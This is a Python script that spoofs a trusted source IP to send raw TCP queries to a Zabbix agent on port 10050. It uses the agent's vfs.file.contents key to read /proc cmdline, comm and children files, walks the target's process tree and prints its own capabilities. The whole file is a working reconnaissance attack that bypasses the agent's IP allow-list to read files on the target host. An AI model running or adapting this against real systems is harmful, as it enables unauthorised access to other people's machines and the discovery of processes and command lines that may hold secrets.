#!/usr/bin/env python3
import json
import os
import subprocess
import time
from collections import deque

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))


def get_text(client, target_ip, key, timeout=2.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=1, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    if isinstance(body, str):
        return body, r
    return None, r


def main():
    print("=== PROC_TREE_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    print("CAPS", subprocess.getoutput("grep -E '^(CapInh|CapPrm|CapEff|CapBnd|NoNewPrivs|Seccomp)' /proc/self/status"))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)

    client = RawTCPClient(IFACE, own_ip)
    try:
        queue = deque([(1, 0)])
        seen = set()
        results = []
        while queue and len(seen) < 60:
            pid, depth = queue.popleft()
            if pid in seen or pid <= 0:
                continue
            seen.add(pid)
            children_text, _ = get_text(client, target_ip, f"vfs.file.contents[/proc/{pid}/task/{pid}/children]")
            children = []
            if children_text and not children_text.startswith("ZBX_NOTSUPPORTED"):
                try:
                    children = [int(x) for x in children_text.split() if x.isdigit()]
                except Exception:
                    children = []
            cmdline, _ = get_text(client, target_ip, f"vfs.file.contents[/proc/{pid}/cmdline]")
            comm = None
            if not cmdline or cmdline.startswith("ZBX_NOTSUPPORTED") or not cmdline.strip("\x00 "):
                comm, _ = get_text(client, target_ip, f"vfs.file.contents[/proc/{pid}/task/{pid}/comm]")
            status = None
            if pid != 1:
                status = None
            rec = {
                "pid": pid,
                "depth": depth,
                "children": children,
                "cmdline": (cmdline or "").replace("\x00", " ").strip()[:600] if cmdline and not cmdline.startswith("ZBX_NOTSUPPORTED") else cmdline,
                "comm": comm.strip() if isinstance(comm, str) else comm,
            }
            results.append(rec)
            print("PROC_NODE", json.dumps(rec, ensure_ascii=False))
            if depth < 3:
                for child in children:
                    if child not in seen and len(seen) + len(queue) < 60:
                        queue.append((child, depth + 1))
        print("PROC_TOTAL", len(results))
    finally:
        client.close()
    print("=== PROC_TREE_DONE ===")


if __name__ == "__main__":
    main()
